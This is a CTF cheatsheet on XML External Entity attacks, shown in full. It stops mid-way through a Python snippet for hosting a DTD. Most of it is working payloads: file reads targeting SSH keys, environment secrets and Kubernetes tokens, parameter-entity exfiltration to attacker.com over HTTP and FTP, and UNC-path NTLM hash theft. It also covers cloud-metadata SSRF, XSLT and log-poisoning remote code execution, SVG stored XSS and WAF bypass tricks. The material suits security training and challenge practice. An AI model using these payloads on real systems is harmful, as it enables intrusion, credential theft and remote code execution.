# XXE — Hard CTF Web Cheatsheet

> XML External Entity. Goal in CTF: turn `<?xml ...>` parsing into **file read**, **SSRF**, **RCE**, or **OOB exfil**.
> Easy CTF = paste classic `<!ENTITY x SYSTEM "file:///etc/passwd">` and win. Hard CTF = parser is hardened + DTD is denied + no output is reflected + the entry point is a SVG/DOCX/SAML/SOAP/JWT-wrapper, not a raw POST. Optimize for fingerprinting + parameter-entity OOB.

---

## 0. The CTF mental model (read this first)

An XXE challenge has 5 walls:

1. **Surface wall** — is XML actually parsed? Where does it enter? (POST body, SOAP, REST-with-XML, SVG upload, DOCX upload, RSS import, SAML, OOXML, XMP image metadata, sitemap.xml, RPC).
2. **Parser wall** — which parser? (libxml2, Xerces, MSXML, lxml, ElementTree, Nokogiri, Go encoding/xml, .NET XmlDocument/XmlReader). Each has its own quirks + which entities are blocked.
3. **Entity wall** — is external entity loading enabled? Parameter entities? `LOAD_DTD`? `XInclude`? `Schema`?
4. **Channel wall** — is output reflected (in-band)? Error reflected (error-based)? Nothing visible (OOB only)?
5. **Sandbox/privilege wall** — what does the parser process let you read? sandboxed? running as root? has outbound HTTP?

Hard CTF = walls 3+4+5 stacked. Easy CTF = wall 1 only.

### Signals it's an XXE challenge

- `Content-Type: application/xml`, `text/xml`, `application/soap+xml`, `application/xhtml+xml`.
- API accepts JSON or XML and you can switch with `Content-Type`.
- File-upload accepts `.svg`, `.docx`, `.xlsx`, `.pptx`, `.xml`, `.rss`, `.atom`, `.kml`, `.gpx`, `.xmp`, `.epub`, `.config`, `.plist`.
- Error pages mention `libxml`, `Xerces`, `lxml`, `MSXML`, `SAXParser`, `DocumentBuilder`, `XmlDocument`, `xmlsec`, `Nokogiri`.
- SAML / SSO / OAuth-with-metadata / WS-Federation.
- Sitemap importer, OPML importer, RSS reader, RPC endpoint.
- `<?xml version="1.0"?>` echo in response.
- "PDF generated from your XML/SVG".
- Wikipedia/Confluence/Jira/Bitbucket-style markup importer.

### Identification signals

- Send a benign XML body — server returns parsed values? It parses.
- Drop `<!DOCTYPE foo [<!ENTITY x "WIN">]>` + reference `&x;` → if `WIN` appears in response, entity expansion works.
- Switch `Content-Type: application/xml` ↔ `application/json` on a JSON endpoint — sometimes server quietly accepts XML.
- 500 errors mentioning `XMLParseError` / `entity declared not parsed` / `undefined entity` confirm parser.

---

## 1. Detection — universal probes

### 1.1 The 4-stage probe ladder

Run in order, cheapest → loudest:

**Stage 1 — basic XML body accepted?**

```xml
<?xml version="1.0"?>
<a>hello</a>
```

Look for the parser running (200 + maybe reflection or different error than malformed).

**Stage 2 — internal entity (no DTD, no network)**

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x "WIN">]>
<r>&x;</r>
```

If `WIN` appears in response → entity expansion enabled. Almost always allowed even on "hardened" parsers, since it's pure-internal.

**Stage 3 — external entity (file://)**

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<r>&x;</r>
```

If `/etc/passwd` content lands in response → classic XXE → done.

**Stage 4 — external entity OOB (no reflection)**

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "http://OOB.attacker.com/probe">]>
<r>&x;</r>
```

If `OOB.attacker.com/probe` is hit on your Burp Collaborator / interactsh → blind XXE confirmed. Now pivot to parameter-entity exfil (§5).

### 1.2 Universal polyglot probe

A single body that triggers errors useful for fingerprinting:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY ext SYSTEM "http://OOB.attacker.com/in-band">
  <!ENTITY % par "%ext;">
]>
<root>&ext;</root>
```

Send → grep error class + grep OOB log.

### 1.3 Error-class fingerprint

| Error fragment                                                | Parser                        |
|---------------------------------------------------------------|-------------------------------|
| `xmlParseEntityRef: no name`                                  | libxml2 (PHP / Python lxml / Nokogiri) |
| `Premature end of data in tag`                                | libxml2                       |
| `Entity not declared`                                         | Java JAXP / Xerces            |
| `org.xml.sax.SAXParseException`                               | Java SAX                      |
| `javax.xml.bind.UnmarshalException`                           | JAXB                          |
| `System.Xml.XmlException` / `System.Xml.XmlDocument`          | .NET XmlDocument              |
| `Microsoft.XML4.0` / `MSXML3`                                 | MSXML                         |
| `xml.etree.ElementTree.ParseError`                            | Python ElementTree            |
| `lxml.etree.XMLSyntaxError`                                   | Python lxml                   |
| `Nokogiri::XML::SyntaxError`                                  | Ruby Nokogiri                 |
| `xml: syntax error`                                           | Go encoding/xml               |
| `Sax::Exception`, `expat`                                     | Expat (Perl/Ruby)             |
| `org.apache.xerces.*`                                         | Xerces                        |

---

## 2. Parser fingerprint decision tree

```
Parser?
├─ libxml2 (PHP/Python-lxml/Nokogiri/Ruby)
│   default: LIBXML_NOENT = entities OFF by default since PHP 8 / libxml2 2.9.0
│   but LIBXML_DTDLOAD often left ON → param-entity OOB works
│   php://filter wrappers when PHP is reader → base64 file exfil
├─ Java JAXP (Xerces / SAX / DOM / JAXB / DocumentBuilder)
│   default: external entity processing OFF since 2014 (but legacy apps still vuln)
│   FEATURE_SECURE_PROCESSING may not block external DTDs
│   "FEATURE_LOAD_EXTERNAL_DTD" knob
├─ .NET XmlDocument / XmlReader
│   XmlDocument default UNSAFE pre-.NET 4.5.2  (DTD allowed)
│   XmlReader default safe; XmlTextReader unsafe
│   XmlResolver = null disables external refs
├─ MSXML (classic Windows, IE)
│   resolveExternals + validateOnParse → very permissive
├─ Python ElementTree
│   no external entity processing by default (since 3.7.1+)
│   `defusedxml` blocks all
├─ Python lxml
│   resolve_entities=True by default
│   load_dtd often disabled at parser create
├─ Ruby Nokogiri
│   NONET option default ON since 1.10; DTDLOAD off
│   but EXTERNAL/DTDLOAD can be toggled by app
├─ Go encoding/xml
│   no DOCTYPE / entity support at all → XXE basically dead
│   (but some apps wrap with xpath/xmldom → revives)
└─ Unknown
   → throw §1.2 polyglot, read error class
```

### 2.1 Quick fingerprint payloads (paste in 1 request each)

```xml
<!-- libxml2 / PHP -->
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]>
<r>&x;</r>
```

```xml
<!-- Java JAXP -->
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "jar:file:///opt/app.war!/WEB-INF/web.xml">]>
<r>&x;</r>
```

```xml
<!-- .NET -->
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///c:/windows/win.ini">]>
<r>&x;</r>
```

Whichever returns content (or fails differently) tells you the parser.

---

## 3. Classic XXE — in-band file read

### 3.1 Vanilla file read

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<r>&x;</r>
```

Reflection target = wherever the app echoes `<r>`'s text content. Common: error message, generated PDF, account name field, comment body.

### 3.2 Common file targets

| Target                                          | What you get                       |
|-------------------------------------------------|------------------------------------|
| `/etc/passwd`                                   | users                              |
| `/etc/hosts`                                    | host map                           |
| `/etc/hostname`                                 | container/VM name                  |
| `/proc/self/environ`                            | env vars (secrets!)                |
| `/proc/self/cmdline`                            | full invocation                    |
| `/proc/self/cwd/<file>`                         | files relative to working dir      |
| `/proc/self/status`                             | UID/GID/caps                       |
| `/proc/self/maps`                               | memory map (lib paths)             |
| `/proc/1/environ`                               | container init env                 |
| `/etc/shadow`                                   | hashes (root only)                 |
| `/root/.ssh/id_rsa`                             | SSH key                            |
| `/root/.bash_history`                           | commands                           |
| `/var/log/apache2/access.log`                   | log poison + LFI = RCE             |
| `/var/log/nginx/access.log`                     | same                               |
| `/var/log/auth.log`                             | login attempts                     |
| `/etc/apache2/sites-enabled/000-default.conf`   | vhost config                       |
| `/etc/nginx/nginx.conf`                         | nginx config                       |
| `/usr/local/etc/php/php.ini`                    | PHP config                         |
| `/var/www/html/index.php` (or app entry)        | source                             |
| `/var/www/html/.env`                            | secrets                            |
| `/var/run/secrets/kubernetes.io/serviceaccount/token` | K8s SA token                |
| `/.dockerenv`                                   | exists → in Docker                 |
| `/proc/sys/kernel/random/boot_id`               | boot ID                            |
| `/etc/issue` / `/etc/lsb-release`               | OS version                         |
| `c:/windows/win.ini`                            | Windows                            |
| `c:/windows/system32/drivers/etc/hosts`         | Windows                            |
| `c:/users/<user>/Desktop/flag.txt`              | flag                               |

### 3.3 Encoding pitfalls (in-band)

XML rejects characters that aren't valid in its text content. PHP/etc binary or `<` characters can break parsing.

- Wrap output in CDATA via a chained entity (see §6).
- Use PHP filter to base64-encode the file before it lands (§3.4).
- Use UTF-7 or UTF-16 to dodge keyword filters.

### 3.4 PHP filter wrapper (the cheat code)

When parser is libxml2 on PHP:

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/index.php">]>
<r>&x;</r>
```

Result is base64 — no XML-breaking chars, no `<?php` parser-confusion. Decode locally.

Chain multiple filters:

```
php://filter/read=convert.base64-encode|convert.iconv.utf-8.utf-16le/resource=/path
php://filter/convert.base64-encode/convert.iconv.utf-8.utf-7/resource=/path
```

For zlib-compressed files:

```
php://filter/zlib.inflate|convert.base64-encode/resource=/path/file.gz
```

### 3.5 expect:// (PHP RCE if `expect` ext loaded — rare)

```xml
<!DOCTYPE r [<!ENTITY x SYSTEM "expect://id">]>
<r>&x;</r>
```

### 3.6 jar:// (Java)

Read any file from inside a JAR/WAR:

```xml
<!DOCTYPE r [<!ENTITY x SYSTEM "jar:file:///opt/app.war!/WEB-INF/web.xml">]>
<r>&x;</r>
```

Also pivots to remote: `jar:http://atk.com/a.jar!/x` — downloads, opens.

### 3.7 netdoc:// (older Java)

Same as file://. `netdoc:` was a Sun-internal scheme that bypassed some filters.

```xml
<!DOCTYPE r [<!ENTITY x SYSTEM "netdoc:///etc/passwd">]>
```

### 3.8 Windows file:// quirks

```
file:///c:/windows/win.ini       → standard
file:///\\\\attacker.com\\share  → UNC → NTLM hash theft
\\\\attacker.com\\x              → no file:// prefix, raw UNC
```

UNC paths cause Windows to authenticate to attacker SMB → captured NetNTLMv2 hash → crack offline.

---

## 4. Error-based XXE

When the response is hidden but errors are reflected, force a parse error that contains your read.

### 4.1 The Java classic

Trick the parser into trying to read your file *as a DTD*:

```xml
<?xml version="1.0"?>
<!DOCTYPE r [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
  %eval;
  %error;
]>
<r></r>
```

Java's `FileNotFoundException` message includes the path that failed → contains `/etc/passwd`'s contents.

### 4.2 The "exception leaks DTD content"

```xml
<?xml version="1.0"?>
<!DOCTYPE r [
  <!ENTITY % data SYSTEM "file:///etc/passwd">
  <!ENTITY % wrap "<!ENTITY ent 'broken%data;'>">
  %wrap;
]>
<r>&ent;</r>
```

Some parsers (Xerces variants) include the offending entity expansion in the error → leaks.

### 4.3 Error-based on Python lxml

```xml
<?xml version="1.0"?>
<!DOCTYPE r [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % start "<!ENTITY &#37; e SYSTEM 'invalid://%file;'>">
  %start;
  %e;
]>
<r/>
```

lxml emits `Error reading file 'invalid://<contents>'` style errors.

### 4.4 .NET error leak

Try `<!DOCTYPE` referencing a malformed URI containing the file content. .NET's `XmlException.Message` echoes part of the URI.

---

## 5. Blind XXE (OOB) — the modern bread-and-butter ⭐⭐⭐

When **no** output is reflected and **no** error contains the data, you need an Out-Of-Band channel.

The trick: **parameter entities** (`%`) can be defined in an *external* DTD that *you* host. The DTD's evaluation can be made to fire an HTTP request whose URL contains the file content.

### 5.1 Inline payload (request to the target)

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY % ext SYSTEM "http://attacker.com/x.dtd"> %ext;]>
<r>&exfil;</r>
```

### 5.2 Hosted x.dtd (on attacker.com)

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % wrap "<!ENTITY exfil SYSTEM 'http://attacker.com/?d=%file;'>">
%wrap;
```

Flow:
1. Target fetches your DTD.
2. Target reads `/etc/passwd` into `%file`.
3. Target builds `exfil` whose SYSTEM URL contains `%file;` content.
4. Target tries to resolve `exfil` → HTTP GET to `attacker.com/?d=<file content>`.

You read the URL on your Collaborator/interactsh/webhook.site/listener.

### 5.3 Why nested entities matter (the `%` escape)

You cannot embed `%file;` inside the value of another ENTITY directly — XML parser yells "PEReferences forbidden in internal subset". So you wrap the embed inside a *parameter entity that produces the inner ENTITY definition string*:

```
<!ENTITY % wrap "<!ENTITY &#x25; exfil SYSTEM 'http://atk/?d=%file;'>">
%wrap;
%exfil;
```

`&#x25;` = `%` literal, so the inner `<!ENTITY %` is reconstructed after substitution.

### 5.4 Hosted x.dtd — full template (works for most parsers)

```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % wrap "<!ENTITY &#x25; send SYSTEM 'http://attacker.com/log?d=%file;'>">
%wrap;
%send;
```

Notes:
- For PHP target: use `php://filter` to base64 — encoded data survives the HTTP URL.
- For non-PHP: send raw, but newlines/`<`/`&` may break the URL → URL-encode or chunk.

### 5.5 Multi-line exfil — FTP trick (for binary / multi-line)

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % wrap "<!ENTITY &#x25; send SYSTEM 'ftp://attacker.com:2121/%file;'>">
%wrap;
%send;
```

Run a tiny FTP server on port 2121 (or 21) — the target dials in to `USER` with the filename. The filename = file content. FTP tolerates multi-line in the protocol stream better than HTTP URL.

Tools: `xxeftp.py` (well-known PoC), `XXEinjector` (auto).

### 5.6 Multi-stage parameter entity chain (when error-based ALSO needed)

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % start "<!ENTITY &#37; err SYSTEM 'file:///nonexistent/%file;'>">
%start;
%err;
```

→ "FileNotFoundException: /nonexistent/<file contents>" → leaks if error reflected.

### 5.7 OOB channels (when HTTP outbound is blocked)

- DNS (always reachable): `http://%file;.attacker.com/` won't work since `%file;` has slashes/newlines. Use a *constant* DNS callback first to confirm DNS works, then base64-encode the file and chunk it into hostnames.
- FTP (often unblocked): see 5.5.
- LDAP: `ldap://attacker.com/<file>?...`.
- gopher: rare but works in some libxml2 builds.

---

## 6. CDATA wrapping (binary / special chars)

When the file contains `<`, `>`, `&`, raw binary — XML parser refuses to inline. Solutions:

### 6.1 PHP base64 filter (best — see §3.4)

### 6.2 Internal CDATA wrap (rarely works)

```xml
<!ENTITY % start "<![CDATA[">
<!ENTITY % data SYSTEM "file:///etc/passwd">
<!ENTITY % end "]]>">
<!ENTITY % all "<!ENTITY out '%start;%data;%end;'>">
%all;
```

Many parsers will fail or refuse this. Test before relying.

### 6.3 Encode at source

Use PHP filter (`convert.base64-encode`) — universally safe.

### 6.4 UTF-7 (older parsers)

`<?xml version="1.0" encoding="UTF-7"?>` then payload encoded in UTF-7 → bypasses naive `<!ENTITY` regex denylists.

---

## 7. XInclude — when DOCTYPE is blocked ⭐⭐

Many "hardened" apps disable `<!DOCTYPE>` parsing but leave **XInclude** on (it's a separate spec). Use:

```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</root>
```

For HTTP fetch:

```xml
<xi:include href="http://internal.app/secret"/>
```

`parse="text"` includes raw content; `parse="xml"` includes parsed XML. For non-XML files (logs, INI, scripts), use `parse="text"`.

XInclude works in:
- Java (Xerces with `XIncludeFilter` enabled — common in old Spring apps).
- libxml2 (if `XINCLUDE` flag set when parsing).
- .NET via specific stack.

**Modern CTF gold**: many "secure" XML configs explicitly turn off entity processing but leave XInclude available because devs don't realize it's a separate attack surface.

---

## 8. SVG XXE ⭐⭐⭐

SVG is XML. Upload an SVG with XXE → server-side conversion (e.g., ImageMagick, Inkscape, librsvg) parses it → file read / SSRF.

### 8.1 Classic SVG XXE

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200">
  <text font-size="16" x="0" y="20">&xxe;</text>
</svg>
```

Upload as `avatar.svg`. Profile renders the SVG via `<img>` or converts to PNG. If conversion: PNG contains the file content as a text overlay.

### 8.2 Blind SVG XXE (OOB)

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [<!ENTITY % ext SYSTEM "http://attacker.com/x.dtd"> %ext;]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200">
  <text x="0" y="20">&exfil;</text>
</svg>
```

### 8.3 SVG + JS (browser-context)

When SVG is rendered in browser (avatar, profile picture, banner):

```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <script type="text/javascript">alert(document.domain)</script>
</svg>
```

→ stored XSS. Many file-upload filters allow .svg because "it's an image".

### 8.4 SVG via XInclude (when DOCTYPE blocked)

```xml
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xi="http://www.w3.org/2001/XInclude">
  <text x="0" y="20"><xi:include parse="text" href="file:///etc/passwd"/></text>
</svg>
```

### 8.5 SVG → SSRF

```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <image href="http://169.254.169.254/latest/meta-data/" width="200" height="200"/>
</svg>
```

Image-converter follows the href server-side → metadata fetched → embedded in SVG output you download.

---

## 9. Office Open XML (DOCX / XLSX / PPTX) ⭐⭐

DOCX/XLSX/PPTX are ZIP archives containing XML files. Server-side processors (Apache POI, OpenXML SDK, python-docx, LibreOffice headless) parse them → XXE.

### 9.1 Attack workflow

1. Take a benign `.docx`. Unzip it.
2. Edit `word/document.xml` (or `xl/workbook.xml` for XLSX, `ppt/presentation.xml` for PPTX) — add a DOCTYPE with XXE.
3. Re-zip with the same structure (the file `[Content_Types].xml` is critical).
4. Upload as a document. Server parses → XXE fires.

### 9.2 Edited document.xml

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE w:document [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p><w:r><w:t>&xxe;</w:t></w:r></w:p>
  </w:body>
</w:document>
```

For OOB blind:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE w:document [<!ENTITY % ext SYSTEM "http://atk.com/x.dtd"> %ext;]>
<w:document xmlns:w="...">
  <w:body><w:p><w:r><w:t>&send;</w:t></w:r></w:p></w:body>
</w:document>
```

### 9.3 Tools

- `oxml-xxe` — auto-injects payloads into DOCX/XLSX/PPTX.
- `docem` — same idea.

### 9.4 XLSX-specific gold

When XLSX is parsed by `apache poi` or `python openpyxl`, the parser walks every `xl/*.xml` file. Inject into:

- `xl/workbook.xml`
- `xl/sharedStrings.xml`
- `xl/worksheets/sheet1.xml`
- `xl/styles.xml`

Sometimes only one is processed — try all.

### 9.5 OOXML formula injection (adjacent)

Not XXE strictly, but worth knowing: `=cmd|'/C calc'!A1` in a cell runs on Excel-render — different bug class, same upload surface.

---

## 10. SOAP XXE ⭐⭐

SOAP = XML envelope. Any SOAP endpoint is a candidate.

```xml
<?xml version="1.0"?>
<!DOCTYPE soap:Envelope [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <getUser><id>&xxe;</id></getUser>
  </soap:Body>
</soap:Envelope>
```

If `id` is echoed in fault → file read. Else use OOB.

WSDL-driven services may strip DOCTYPE; SOAP-Fault often leaks parse errors verbatim.

---

## 11. SAML XXE ⭐⭐⭐

SAML AuthnRequest / Response is signed XML. If the parser processes DOCTYPE *before* signature validation, XXE works pre-auth.

```xml
<?xml version="1.0"?>
<!DOCTYPE samlp:Response [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<samlp:Response ...>
  <saml:Issuer>&xxe;</saml:Issuer>
  ...
</samlp:Response>
```

Targets:
- IdP metadata endpoint (often unsigned + auto-fetched).
- ACS (Assertion Consumer Service).
- SLO (Single Logout).

Modern SAML libraries (`xmlsec`, `OneLogin Toolkit`, `pysaml2`) disable DTD by default — but older versions / custom-rolled signature validators are vulnerable.

Pair with **SAML XSW** (Signature Wrapping) for full pre-auth ATO chains.

---

## 12. XSLT injection (XML's evil twin) ⭐⭐

When app accepts user-controlled XSLT (transformer), it's basically scripting:

```xml
<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:value-of select="document('/etc/passwd')"/>
  </xsl:template>
</xsl:stylesheet>
```

XSLT extensions (Xalan, Saxon, libxslt) let you call Java/PHP/system functions:

```xml
<!-- Java/Xalan -->
<xsl:stylesheet ... xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime"
                    xmlns:ob="http://xml.apache.org/xalan/java/java.lang.Object">
  <xsl:template match="/">
    <xsl:variable name="rtobject" select="rt:getRuntime()"/>
    <xsl:variable name="process" select="rt:exec($rtobject,'id')"/>
  </xsl:template>
</xsl:stylesheet>
```

```xml
<!-- PHP/libxslt with registered PHP functions -->
<xsl:stylesheet ... xmlns:php="http://php.net/xsl">
  <xsl:template match="/">
    <xsl:value-of select="php:function('shell_exec','id')"/>
  </xsl:template>
</xsl:stylesheet>
```

```xml
<!-- Saxon -->
<xsl:stylesheet ... xmlns:saxon="http://saxon.sf.net/">
  <xsl:template match="/">
    <xsl:value-of select="saxon:system-property('user.dir')"/>
  </xsl:template>
</xsl:stylesheet>
```

Detect XSLT: app accepts `.xsl`/`.xslt` upload, or you can supply `<?xml-stylesheet?>`, or it's a "report generator" that transforms data.

---

## 13. Billion Laughs / Quadratic Blowup (DoS) — for completeness

XML expansion attacks. Almost always out of scope in CTF (DoS = N/A), but recognize:

```xml
<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
  <!-- ... up to lol9 = 1B "lol" -->
]>
<lolz>&lol9;</lolz>
```

Modern parsers detect & block (`MAX_ENTITY_EXPANSIONS`).

---

## 14. XML Schema (XSD) injection

When app loads a user-controlled XSD or schema, you can include external entities or `<xs:include schemaLocation="http://atk.com/x.xsd">`. Rare in CTF.

---

## 15. WAF / filter bypass arsenal

### 15.1 Keyword/regex blacklists

| Blocked              | Bypass                                                                |
|----------------------|-----------------------------------------------------------------------|
| `SYSTEM`             | UTF-16 / UTF-7 encoded body; case (some lex are case-sensitive on schemes but not keywords) |
| `<!DOCTYPE`          | Whitespace tricks: `<!  DOCTYPE`, tab, newline; UTF-7 encoded         |
| `<!ENTITY`           | Same; or use **XInclude** entirely (§7)                                |
| `file://`            | `netdoc:`, `jar:`, `php://filter`, `expect:`, no-scheme `/etc/passwd`  |
| `http://`            | `https://`, `ftp://`, `ldap://`, no-scheme `//atk.com/x`               |
| `attacker.com`       | use IP, decimal IP, hex IP (see SSRF bypass table)                     |
| `<?xml`              | omit declaration; XML parsers tolerate                                 |
| DOCTYPE in body      | wrap in CDATA via SVG with namespace                                   |

### 15.2 Encoding bypass

Send body as `Content-Type: application/xml; charset=utf-16` with body in UTF-16. Many WAFs only inspect UTF-8.

```bash
echo -n '<?xml...XXE_PAYLOAD...?>' | iconv -t UTF-16LE > body.bin
curl -X POST --data-binary @body.bin \
     -H 'Content-Type: application/xml; charset=utf-16le' \
     https://target.com/api
```

### 15.3 Content-Type switch

App accepts JSON? Try sending XML with `Content-Type: application/xml` — some XML frameworks parse anyway.

```
Content-Type: text/xml
Content-Type: application/xml
Content-Type: application/soap+xml
Content-Type: application/xhtml+xml
Content-Type: text/html         (HTML5 entity parsing — limited)
```

### 15.4 Smuggled DOCTYPE inside CDATA-then-out

```xml
<r><![CDATA[<!DOCTYPE]]>r [<!ENTITY x SYSTEM "...">]><r>&x;</r>
```

Rarely works but cheap to try.

### 15.5 XInclude smuggling (DOCTYPE allowlist bypass)

Already covered §7 — use when DOCTYPE alone is blocked.

### 15.6 Lowercase XML pre-pass + uppercase keyword

If WAF lowercases body before regex but parser is case-insensitive:

```
<!DocType r [<!EnTiTy x SYSTEM "...">]>
```

---

## 16. XXE → RCE chains (the money)

### 16.1 PHP `expect://` (when ext loaded)

```xml
<!ENTITY xxe SYSTEM "expect://id">
```

`expect` PECL extension allows command execution. Rare in CTF unless explicitly enabled.

### 16.2 Java JNDI / LDAP (Log4Shell-adjacent)

`jndi:ldap://atk.com/o` inside a Java-XML-resolved entity → Log4Shell-style RCE if Spring/Tomcat ≤ legacy. Mostly works via XSLT extension functions (§12).

### 16.3 PHP file write via `php://filter/write` (PHP ≥7.4)

```xml
<!ENTITY x SYSTEM "php://filter/write=convert.base64-decode/resource=/var/www/html/s.php">
```

Write base64-decoded content to a path. Requires uploading a file with controlled content that lands in `<r>` text.

### 16.4 XXE + LFI + log poison → RCE

1. XXE-read `/var/log/apache2/access.log` → confirm log location.
2. Inject PHP via `User-Agent: <?php system($_GET[0]);?>` in any request to target.
3. XXE-read the log: the PHP is now in the log.
4. If app `include`s the log → RCE. (Or trigger LFI separately.)

### 16.5 XXE → SSRF → metadata → cloud ATO (the big one)

```xml
<!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/role/">
```

Reflected → AWS IAM creds → flag in S3.

For IMDSv2 (token required), XXE can't set the PUT header — pivot to a different SSRF.

(See SSRF cheatsheet §7 for full cloud metadata arsenal.)

### 16.6 XXE → Internal HTTP → second bug

Use XXE as SSRF to talk to internal services (admin panel, internal API, port-scan via response time).

### 16.7 XXE → NTLM hash theft (Windows)

```xml
<!ENTITY x SYSTEM "file:////attacker.com/share">
```

Windows tries to authenticate to your SMB → captured hash → crack offline.

Run `responder` or `impacket-smbserver` on your box.

### 16.8 XXE → file write (Java w/ writable filesystem)

Java's URL handlers can sometimes write. Combine with `jar:file:` URL pointing to a manipulable archive.

---

## 17. Recent hard-CTF XXE archetypes (2023–2026)

What "hard XXE" actually looks like in modern HTB/PicoCTF/DiceCTF/SekaiCTF/N1CTF/0CTF events:

1. **OOB-only Java XXE with hosted DTD** — DOCTYPE allowed, but no reflection. Hosted-DTD param-entity flow → file exfil. The classic "wait for Collaborator callback" pattern.
2. **SVG XXE on profile picture upload** — server uses ImageMagick to convert SVG → PNG. PNG embeds `/etc/passwd` text. Profile picture leaks flag.
3. **DOCX XXE for "convert to PDF" endpoint** — Apache POI parses → param-entity exfil. Modify `word/document.xml` only.
4. **SAML XXE pre-auth** — IdP metadata XML imported automatically. DOCTYPE processed before signature check.
5. **XInclude bypass of "DOCTYPE blocked" config** — devs disabled DOCTYPE but left XInclude on Xerces.
6. **PHP libxml + `php://filter` chain** — output base64-encoded, decode to reveal PHP source containing DB creds → SQL.
7. **XLSX XXE via openpyxl** — every `xl/*.xml` is parsed. Inject into `sharedStrings.xml`.
8. **XSLT injection via "report exporter"** — user uploads `.xsl` for "custom report format" → Saxon extension functions → RCE.
9. **Blind XXE via FTP** — HTTP outbound blocked, FTP not. Custom FTP listener captures multi-line file content.
10. **XXE → SSRF → internal `/admin` endpoint** — host firewall lets only XXE-parser server reach `/admin`. Pivot to flag.
11. **XXE through GraphQL "import schema" feature** — GraphQL SDL is parsed via XML internally in some servers (rare but documented).
12. **XXE via RSS feed importer** — admin paste a URL, server fetches & parses XML. Hosted RSS triggers XXE.
13. **OOXML formula+XXE combo** — single XLSX upload triggers XXE *and* formula injection.
14. **XXE inside SOAP envelope** — corporate SOAP API still uses XML. Old `axis2`/`xfire`.
15. **DOCX XXE → cloud-meta** — Java DOCX parser reaches IMDS via param-entity, downloads role creds, returns in error.
16. **XXE in PDF generator** (XMP metadata embedded in PDF) — uncommon, devastating.
17. **XXE in `web.config` / `app.config` parser** — IIS-style apps that re-parse user-provided config.
18. **XInclude into a binary file** — XInclude `parse="text"` reads raw, dumps into rendered output.
19. **XXE + DTD-cache pollution** — first request poisons parser's DTD cache, later requests use poisoned entities.
20. **XXE via Kotlin/Spring `XmlMapper`** — Jackson-XML default config sometimes vulnerable.

---

## 18. Tools

| Tool                       | Use                                                                  |
|----------------------------|----------------------------------------------------------------------|
| **Burp Collaborator**      | OOB DNS/HTTP/FTP catch-all. Required.                                |
| **interactsh-client**      | Offline OOB; same idea.                                              |
| **XXEinjector**            | Auto-test XXE with hosted-DTD + FTP exfil + OOB.                     |
| **xxeftp / xxeserv**       | Lightweight FTP listeners for multi-line exfil.                      |
| **oxml-xxe**               | Inject XXE into DOCX/XLSX/PPTX/ODT.                                  |
| **docem**                  | Same as oxml-xxe.                                                    |
| **dtd-finder**             | Find loadable system DTDs to weaponize (when no hosted DTD allowed). |
| **dnscat2 / dnschef**      | DNS-based exfil server.                                              |
| **`impacket-smbserver`**   | Capture NTLM hashes via UNC.                                         |
| **`responder`**            | Same.                                                                |
| **PayloadsAllTheThings/XXE**| Payload library.                                                    |
| **HackTricks /pentesting-web/xxe-xee-xml-external-entity** | Reference.                       |
| **PortSwigger Web Security Academy — XXE labs** | 9 labs, all attack patterns.                    |
| **Saxon-HE / Xalan**       | Local XSLT test harnesses.                                           |
| **xmllint --noent --loaddtd** | Local libxml2 test of your payload.                              |

### 18.1 Hosting a DTD — minimal Python

```python
# python3 -m http.server 8000 — serves x.dtd from cwd
# x.dtd:
'''
<!ENTITY % file SYSTEM "file:///etc/passwd">
